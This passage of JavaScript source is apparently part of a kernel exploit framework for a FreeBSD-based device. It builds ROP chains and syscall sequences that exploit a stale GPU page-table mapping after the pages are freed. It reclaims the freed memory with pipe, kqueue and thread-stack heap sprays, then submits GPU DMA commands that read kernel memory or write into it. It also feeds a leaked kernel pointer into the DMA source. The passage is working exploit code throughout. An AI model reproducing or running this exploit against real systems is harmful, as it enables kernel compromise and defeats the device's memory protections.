    // IB array entry (16 bytes): {0xc0023f00, addr_lo, addr_hi, size|valid}.
    var IBA = A.malloc(0x10); A.zero(IBA, 0x10);
    A.write32(IBA + 0x0, 0xc0023f00);
    A.write32(IBA + 0x4, lo(CMD));
    A.write32(IBA + 0x8, hi(CMD));
    A.write32(IBA + 0xc, 0x80000000 | IB_DWORDS); // kernel ORs vmid into dword3

    // ioctl arg (16 bytes): {flags=0, num_ibs=1, ib_array_va}.
    var IARG = A.malloc(0x10); A.zero(IARG, 0x10);
    A.write32(IARG + 0x0, 0);
    A.write32(IARG + 0x4, 1);
    A.write64(IARG + 0x8, IBA);

    // Second submit: the WRITE_DATA packet at CMD+0x20.
    var IBA2 = A.malloc(0x10); A.zero(IBA2, 0x10);
    A.write32(IBA2 + 0x0, 0xc0023f00);
    A.write32(IBA2 + 0x4, lo(CMD + 0x20));
    A.write32(IBA2 + 0x8, hi(CMD + 0x20));
    A.write32(IBA2 + 0xc, 0x80000000 | 5);
    var IARG2 = A.malloc(0x10); A.zero(IARG2, 0x10);
    A.write32(IARG2 + 0x0, 0);
    A.write32(IARG2 + 0x4, 1);
    A.write64(IARG2 + 0x8, IBA2);

    var gcpath = A.malloc(16);
    A.write_string(gcpath, '/dev/gc');
    var dmempath = A.malloc(16);
    A.write_string(dmempath, '/dev/dmem0');

    // Poison pattern for DST: if the DMA never runs, DST still shows this.
    var EE = 0xeeeeeeeeeeeeeeeEn;
    var EEBUF = A.malloc(0x1000);
    for (var ez = 0; ez < 0x1000; ez += 8) A.write64(EEBUF + ez, EE);

    // Refresh discriminator: written into P's COW copies after the free. If a
    // later DMA still returns PAT, the GPU PTE is stale; if it returns 0xbb,
    // the GPU PTE was refreshed to the copies.
    var BB = 0xbbbbbbbbbbbbbbbbn;
    var BBBUF = A.malloc(0x1000);
    for (var bz = 0; bz < 0x1000; bz += 8) A.write64(BBBUF + bz, BB);

    // Reclaim-by-pipe-spray: each extra pipe allocates a 16 KiB kernel
    // buffer (fresh pages from the free list) whose content we control.
    var pipeSpray = (s.pipe_spray !== undefined) ? s.pipe_spray : (kwrite ? 16 : 0);
    // kqueue spray: each kqueue() is a malloc(0x128, M_KQUEUE) - the same 320
    // bin we want to reclaim for the kqueue task race. A reclaimed kqueue
    // contains self-pointers at +0x88 (kl_lockarg) and +0xe8 (ta_context), so
    // the DMA dump identifies its own heap address. syscall 362.
    // kq_pre_spray allocates kqueues BEFORE the victim pages are freed: it
    // consumes the 320-bin's cached free slots so the post-free spray must
    // pull fresh slab pages (hopefully ours).
    var kqSpray = (s.kq_spray !== undefined) ? s.kq_spray : 0;
    var kqPreSpray = (s.kq_pre_spray !== undefined) ? s.kq_pre_spray : 0;
    var MARKBUF = A.malloc(0x1000);
    for (var mz = 0; mz < 0x1000; mz += 8) A.write64(MARKBUF + mz, 0x4d4d4d4d4d4d4d4dn);
    var PIPEARR = A.malloc(Math.max(8, pipeSpray * 8)); A.zero(PIPEARR, Math.max(8, pipeSpray * 8));

    var DUMP = A.malloc(SZ); A.zero(DUMP, SZ);
    var PIPEFDS = A.malloc(8); A.zero(PIPEFDS, 8);

    var settle_ts = A.malloc(16); A.zero(settle_ts, 16);
    A.write64(settle_ts + 8, (s.settle_ms !== undefined ? s.settle_ms : 50) * 1000000);
    var wait_ts = A.malloc(16); A.zero(wait_ts, 16);
    A.write64(wait_ts + 8, (s.gpu_wait_ms !== undefined ? s.gpu_wait_ms : 100) * 1000000);

    // ---------- thr_new spray, parked in blocking select() ----------
    // (write-up 3.1: children park in select(0,NULL,NULL,NULL,NULL) so their
    // kernel stacks are stable). By default every child shares ONE user
    // stack: a parked child never returns from select, and syscall entry
    // switches to the kernel stack, so the user stack only holds the
    // identical return frame. That frees the stage budget for many more
    // threads (the write-up used 64-128; each thread's kernel stack is what
    // reclaims our freed pages).
    var kids = (mode === 'map' || isDma || isVaRead) ? 0 : ((s.kids !== undefined) ? s.kids : 24);
    var STACK = s.stack_size || 0x1000;
    var sharedStack = (s.shared_stack !== false);
    var params = [];
    var markers = [];
    var makeChain = function (stack, marker) {
      var L = stack + STACK - 0x200;
      for (var sj = 0; sj < STACK; sj += 8) A.write64(stack + sj, L);
      var q = 0;
      var em = function (v) { A.write64(L + q, v); q += 8; };
      // Prove the child ran: marker = getpid().
      em(T.pop_rax); em(20);
      em(T.syscall_wrapper);
      em(T.pop_rdi); em(marker);
      em(T.store_rax);
      // Park: select(0, NULL, NULL, NULL, NULL) blocks forever.
      var park = q;
      em(T.pop_rax); em(S_select);
      em(T.pop_rdi); em(0);
      em(T.pop_rsi); em(0);
      em(T.pop_rdx); em(0);
      em(T.pop_rcx); em(0);
      em(T.pop_r8);  em(0);
      em(T.syscall_wrapper);
      em(T.pop_rsp); em(L + park);   // loop back if select ever returns
    };
    var sharedStackAddr = 0;
    if (kids > 0 && sharedStack) {
      sharedStackAddr = A.malloc(STACK);
      A.zero(sharedStackAddr, STACK);
      var sharedMarker = A.malloc(8);
      A.write64(sharedMarker, 0xdeadbeef);
      markers.push(sharedMarker);
      makeChain(sharedStackAddr, sharedMarker);
    }
    for (var kk = 0; kk < kids; kk++) {
      var stack = sharedStack ? sharedStackAddr : A.malloc(STACK);
      if (!sharedStack) {
        A.zero(stack, STACK);
        var marker = A.malloc(8);
        A.write64(marker, 0xdeadbeef);
        markers.push(marker);
        makeChain(stack, marker);
      }
      var param = A.malloc(0x68); A.zero(param, 0x68);
      A.write64(param, T.pop_rsp);   // start_func
      A.write64(param + 16, stack);  // stack_base
      A.write64(param + 24, STACK);  // stack_size
      var ctid = A.malloc(8); A.zero(ctid, 8);
      A.write64(param + 48, ctid);   // child_tid
      params.push(param);
    }

    // ---------- the linear plan ----------
    A.meta.probe_start = A.callsLen() + 1;

    // Bisect support: with spec.stop = N, push only the first N calls of the
    // plan. If stop=N hangs but stop=N-1 returns, call N is the blocker.
    var stopAt = s.stop || 0;
    var pushC = function (c) {
      if (!stopAt || A.callsLen() - A.meta.probe_start + 1 < stopAt) A.push(c);
    };
    if (s.set_nofile) pushC(A.syscall(S_setrlimit, [8, RLIM]));

    // Composable plan blocks.
    var blkFillVictim = function () {
      pushC(A.syscall(S_shm_open, [1, 2, 0]));                  // SHM_ANON=(char*)1, O_RDWR
      pushC(A.syscall(S_ftruncate, [SHM_FD, SZ]));
      for (var pw = 0; pw < SZ / 0x1000; pw++) pushC(A.syscall(S_write, [SHM_FD, PATBUF, 0x1000]));
      pushC(A.syscall(S_mmap, [FILL, SZ, PROT_R | PROT_W, MAP_SHARED, SHM_FD, 0]));
      pushC(A.syscall(S_mmap, [P, SZ, PROT_R | GPU_R, MAP_PRIVATE, SHM_FD, 0]));
    };
    var blkWire = function () {
      pushC(A.syscall(S_mlock, [P, SZ]));                       // USER_WIRED
      pushC(A.syscall(S_mprotect, [P, SZ, PROT_R | PROT_W | GPU_R])); // COW clone, no GPU refresh
    };
    var blkFree = function () {
      // The shared FILL mapping still references the pages: with it alive,
      // ftruncate cannot free them and the spray has nothing to reclaim.
      pushC(A.syscall(S_munmap, [FILL, SZ]));
      pushC(A.syscall(S_ftruncate, [SHM_FD, 0]));               // free the old pages
      if (s.write_path) {
        // LATEGPUW: attribute-only rewrite of the stale PTEs (write path).
        pushC(A.syscall(S_mprotect, [P, SZ, PROT_R | PROT_W | GPU_R | GPU_W]));
      }
    };
    var blkCmd = function () {
      if (isDmem) {
        pushC(A.syscall(S_open, [dmempath, 2, 0]));             // /dev/dmem0 -> DMEM_FD
        pushC(A.syscall(S_mmap, [CMD, 0x1000, PROT_R | PROT_W | GPU_R, MAP_SHARED, DMEM_FD, 0]));
      } else {
        pushC(A.syscall(S_shm_open, [1, 2, 0]));
        pushC(A.syscall(S_ftruncate, [CMD_FD, 0x1000]));
        pushC(A.syscall(S_write, [CMD_FD, PM4, IB_DWORDS * 4]));
        pushC(A.syscall(S_mmap, [CMD, 0x1000, PROT_R | PROT_W | GPU_R, MAP_SHARED, CMD_FD, 0]));
      }
    };
    var blkCmd2 = function () {
      // CMD holds two packets: the DMA read at CMD, the WRITE_DATA at CMD+0x20.
      pushC(A.syscall(S_shm_open, [1, 2, 0]));
      pushC(A.syscall(S_ftruncate, [CMD_FD, 0x2000]));
      pushC(A.syscall(S_write, [CMD_FD, PM4, IB_DWORDS * 4]));
      pushC(A.syscall(S_write, [CMD_FD, PM4W, 5 * 4]));
      pushC(A.syscall(S_mmap, [CMD, 0x2000, PROT_R | PROT_W | GPU_R, MAP_SHARED, CMD_FD, 0]));
    };
    var blkDst = function () {
      pushC(A.syscall(S_mmap, [DST, SZ, PROT_R | PROT_W | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE, -1, 0]));
    };
    var blkPipe = function () { pushC(A.syscall(S_pipe, [PIPEFDS])); };
    var blkKqSpray = function () {
      for (var qk = 0; qk < kqSpray; qk++) pushC(A.syscall(S_kqueue, []));
    };
    var blkKqPreSpray = function () {
      for (var qp = 0; qp < kqPreSpray; qp++) pushC(A.syscall(S_kqueue, []));
    };
    // Raise RLIMIT_NOFILE (FreeBSD: resource 8) if the sandbox allows it, so
    // the kqueue spray is not capped by the default fd limit.
    var RLIM = A.malloc(16); A.zero(RLIM, 16);
    A.write64(RLIM, s.nofile || 1024);
    A.write64(RLIM + 8, s.nofile || 1024);
    var blkPipeSpray = function () {
      // Control pipe took PIPE_R/PIPE_W; pipe k then gets PIPE_R+2+2k and
      // PIPE_R+3+2k (read, write). Dump PIPEARR to verify.
      for (var pk = 0; pk < pipeSpray; pk++) {
        pushC(A.syscall(S_pipe, [PIPEARR + pk * 8]));
        pushC(A.syscall(S_write, [PIPE_R + 3 + pk * 2, MARKBUF, 0x1000]));
      }
    };
    var blkPoison = function () {
      for (var poff = 0; poff < SZ; poff += 0x1000) {
        pushC(A.syscall(S_write, [PIPE_W, EEBUF, 0x1000]));
        pushC(A.syscall(S_read, [PIPE_R, DST + poff, 0x1000]));
      }
    };
    var blkOpenGc = function () { pushC(A.syscall(S_open, [gcpath, 2, 0])); };
    var blkSubmit = function () {
      pushC(A.syscall(S_ioctl, [GC_FD, 0xc0108102, IARG]));     // submit the IB
      pushC(A.syscall(S_nanosleep, [wait_ts, 0]));              // let the GPU run
    };
    var blkReadback = function () {
      for (var off = 0; off < SZ; off += 0x1000) {
        pushC(A.syscall(S_write, [PIPE_W, DST + off, 0x1000]));
        pushC(A.syscall(S_read, [PIPE_R, DUMP + off, 0x1000]));
      }
    };
    var PATCHBUF = A.malloc(8);
    A.write64(PATCHBUF, (s.patch_val !== undefined) ? BigInt(s.patch_val) : 0n);
    // Runtime dataflow: copy 8 bytes from a kernel-over-read reply (or a
    // fixed value buffer) into the PM4 DMA source field through the pipe,
    // then rewrite the CMD buffer. This is the only way a leaked value can
    // reach a later call argument in a one-pivot plan.
    var blkPatchSrc = function () {
      var poff = (s.patch_off !== undefined) ? s.patch_off : 0x170;
      var srcbuf = (s.patch_val !== undefined) ? PATCHBUF : (REPLY + poff);
      // Non-blocking ends: a wrong fd guess then returns EAGAIN instead of
      // wedging the page in a blocking read.
      pushC(A.syscall(92, [PIPE_R, 4, 4]));    // fcntl(F_SETFL, O_NONBLOCK)
      pushC(A.syscall(92, [PIPE_W, 4, 4]));
      pushC(A.syscall(S_write, [PIPE_W, srcbuf, 8]));
      pushC(A.syscall(S_read, [PIPE_R, PM4 + 8, 8]));
      pushC(A.syscall(S_write, [CMD_FD, PM4, IB_DWORDS * 4]));
    };
    var blkSpray = function () {
      for (var sp = 0; sp < params.length; sp++) pushC(A.syscall(S_thr_new, [params[sp], 0x68]));
      pushC(A.syscall(S_nanosleep, [settle_ts, 0]));            // let children park
    };

    if (isVaRead) {
      // VA-selective read test: the DMA source becomes a kernel pointer
      // leaked by the KASLR over-read (REPLY+0x170 = &__stack_chk_guard).
      // Pipe first so its fds are the lowest free ones.
      blkPipe();
      blkOpenGc();
      blkCmd();
      blkDst();
      blkPatchSrc();
      blkPoison();
      blkSubmit();
      blkReadback();
    } else if (kwrite) {
      // Kernel-write test: warm up, create the stale PTE, free it, reclaim with
      // marker pipes, make the stale PTE GPU-writable (LATEGPUW) and WRITE a
      // marker through it; then read the pipes back - a changed first dword is
      // a GPU-driven kernel write.
      blkFillVictim();
      blkOpenGc();
      blkCmd2();
      blkDst();
      blkSubmit();                                             // warm-up DMA P->DST
      blkWire();
      blkFree();
      blkPipe();
      blkPipeSpray();
      pushC(A.syscall(S_mprotect, [P, SZ, PROT_R | PROT_W | GPU_R | GPU_W])); // LATEGPUW
      pushC(A.syscall(S_ioctl, [GC_FD, 0xc0108102, IARG2]));    // WRITE_DATA -> P
      pushC(A.syscall(S_nanosleep, [wait_ts, 0]));
      if (s.kwrite_check !== false) {
        // Read the target back (CPU mapping): P shows the COW copies, DST is
        // plain memory. If the WRITE_DATA went there, we see 0xdeadbeef.
        pushC(A.syscall(S_write, [PIPE_W, KWT, 0x10]));
        pushC(A.syscall(S_read, [PIPE_R, DUMP + 0x2000, 0x10]));
      }
      for (var rk = 0; rk < pipeSpray; rk++) {
        pushC(A.syscall(S_read, [PIPE_R + 2 + 2 * rk, DUMP + rk * 0x100, 0x100]));
      }
    } else if (warmup) {
      // WARM-UP order (the write-up says the GPU *fault* establishes the PTEs):
      // open gc + CMD + DST first, submit once while P is fully alive so the
      // GPU touches it, then wire/COW/free and submit the real read.
      blkFillVictim();
      blkOpenGc();
      blkCmd();
      blkDst();
      blkSubmit();                                             // warm-up DMA P->DST
      blkWire();
      blkPipe();                                               // control pipe keeps its fds
      blkKqPreSpray();                                         // drain cached 320-bin slots
      blkFree();
      blkKqSpray();
      blkPipeSpray();
      if (s.refresh_check !== false) {
        // Overwrite P's COW copies with 0xbb through the pipe (CPU mapping).
        for (var boff = 0; boff < SZ; boff += 0x1000) {
          pushC(A.syscall(S_write, [PIPE_W, BBBUF, 0x1000]));
          pushC(A.syscall(S_read, [PIPE_R, P + boff, 0x1000]));
        }
      }
      blkSpray();
      blkPoison();
      blkSubmit();                                             // real DMA
      blkReadback();
    } else {
      blkFillVictim();
      if (!isDma) blkWire();
      if (!isDma && mode !== 'map') blkFree();
      blkCmd();
      blkDst();
      pushC(A.syscall(S_close, [SHM_FD]));                      // frees fd 5 for /dev/gc

      if (mode !== 'map') {
        blkSpray();
        blkPipe();
        blkKqSpray();
        blkPoison();
        if (isDmem) {
          // Copy the PM4 packet into the DMEM-backed CMD mapping via the pipe.
          pushC(A.syscall(S_write, [PIPE_W, PM4, IB_DWORDS * 4]));
          pushC(A.syscall(S_read, [PIPE_R, CMD, IB_DWORDS * 4]));
        }
        blkOpenGc();
        blkSubmit();
        blkReadback();
      }
    }

    A.meta.probe_count = A.callsLen() - A.meta.probe_start + 1;

    // The generic hook caps each PROBE_BUF at 0x40 bytes. For the kwrite test
    // the decisive bytes are the first 0x40 of each pipe readback plus p_after,
    // and they go first so beacon loss cannot swallow them.
    var pb = {};
    if (kwrite) {
      pb['p_after'] = { ptr: DUMP + 0x2000, size: 0x10 };
      for (var pk2 = 0; pk2 < pipeSpray; pk2++) {
        var pt2 = pk2.toString(16);
        while (pt2.length < 2) pt2 = '0' + pt2;
        pb['pk' + pt2] = { ptr: DUMP + pk2 * 0x100, size: 0x40 };
      }
    } else {
      for (var bi = 0; bi < SZ / 0x40; bi++) {
        var tag = bi.toString(16);
        while (tag.length < 2) tag = '0' + tag;
        pb['dst' + tag] = { ptr: DUMP + bi * 0x40, size: 0x40 };
      }
    }
    for (var mk = 0; mk < markers.length; mk++) pb['m' + mk] = { ptr: markers[mk], size: 8 };
    pb['pipefds'] = { ptr: PIPEFDS, size: 8 };
    pb['pipearr'] = { ptr: PIPEARR, size: Math.min(Math.max(8, pipeSpray * 8), 0x40) };
    A.meta.probe_bufs = pb;
  }
};

AGGR_PROBES.gpu_stale_read = AGGR_PROBES_GPU.gpu_stale_read;
